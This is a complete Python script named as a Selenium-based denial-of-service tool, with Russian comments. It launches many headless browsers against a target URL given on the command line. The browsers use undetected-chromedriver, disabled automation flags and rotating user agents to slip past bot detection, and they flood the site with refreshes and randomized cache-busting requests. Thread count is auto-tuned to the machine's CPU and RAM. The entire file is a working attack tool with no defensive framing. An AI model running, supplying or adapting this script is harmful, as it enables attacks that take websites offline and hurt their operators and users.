#!/usr/bin/env python3
# selenium_ddos.py — Selenium DoS без прокси, авто-тюнинг под ноут
# pip install selenium undetected-chromedriver psutil setuptools

import sys, os, time, random, string, threading, psutil
import undetected_chromedriver as uc

TARGET = sys.argv[1] if len(sys.argv) > 1 else "http://example.com"
MAX_THREADS_CAP = int(sys.argv[2]) if len(sys.argv) > 2 else 10

LOCK = threading.Lock()
STATS = {"sent": 0, "err": 0}

UA_LIST = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
]

def auto_tune():
    cpu = psutil.cpu_count(logical=True) or 4
    ram_gb = psutil.virtual_memory().total / (1024**3)
    by_cpu = max(1, cpu // 2)
    by_ram = max(1, int(ram_gb * 1024 / 350))
    threads = min(by_cpu, by_ram, MAX_THREADS_CAP)
    print(f"[*] CPU: {cpu} | RAM: {ram_gb:.1f} GB -> threads: {threads}")
    return threads

def rand_string(n=8):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))

def attack(tid, stop_event):
    while not stop_event.is_set():
        options = uc.ChromeOptions()
        options.add_argument("--headless=new")
        options.add_argument("--disable-gpu")
        options.add_argument("--no-sandbox")
        options.add_argument("--disable-dev-shm-usage")
        options.add_argument("--disable-blink-features=AutomationControlled")
        options.add_argument(f"--user-agent={random.choice(UA_LIST)}")
        options.add_argument("--window-size=1920,1080")
        options.add_argument("--ignore-certificate-errors")
        driver = None
        try:
            driver = uc.Chrome(options=options)
            driver.get(TARGET)
            time.sleep(random.uniform(0.5, 1.5))
            while not stop_event.is_set():
                mode = random.choice(["refresh", "param", "search"])
                if mode == "refresh":
                    driver.refresh()
                elif mode == "param":
                    driver.get(f"{TARGET}?{rand_string(6)}={rand_string(10)}&_={int(time.time()*1000)}")
                else:
                    driver.get(f"{TARGET}/?s={rand_string(12)}&t={int(time.time()*1000)}")
                with LOCK:
                    STATS["sent"] += 1
                time.sleep(random.uniform(0.3, 0.8))
        except Exception as e:
            with LOCK:
                STATS["err"] += 1
            print(f"[{tid}] err: {type(e).__name__}")
            time.sleep(1)
        finally:
            try:
                if driver:
                    driver.quit()
            except Exception:
                pass

def monitor(stop_event):
    while not stop_event.is_set():
        time.sleep(5)
        with LOCK:
            print(f"[*] sent: {STATS['sent']} | err: {STATS['err']}")

def main():
    print(f"[*] target: {TARGET}")
    threads = auto_tune()
    stop_event = threading.Event()
    threading.Thread(target=monitor, args=(stop_event,), daemon=True).start()
    for i in range(threads):
        threading.Thread(target=attack, args=(i, stop_event), daemon=True).start()
    try:
        while True:
            time.sleep(10)
    except KeyboardInterrupt:
        print("\n[!] stopping...")
        stop_event.set()
        time.sleep(2)

if __name__ == "__main__":
    main()
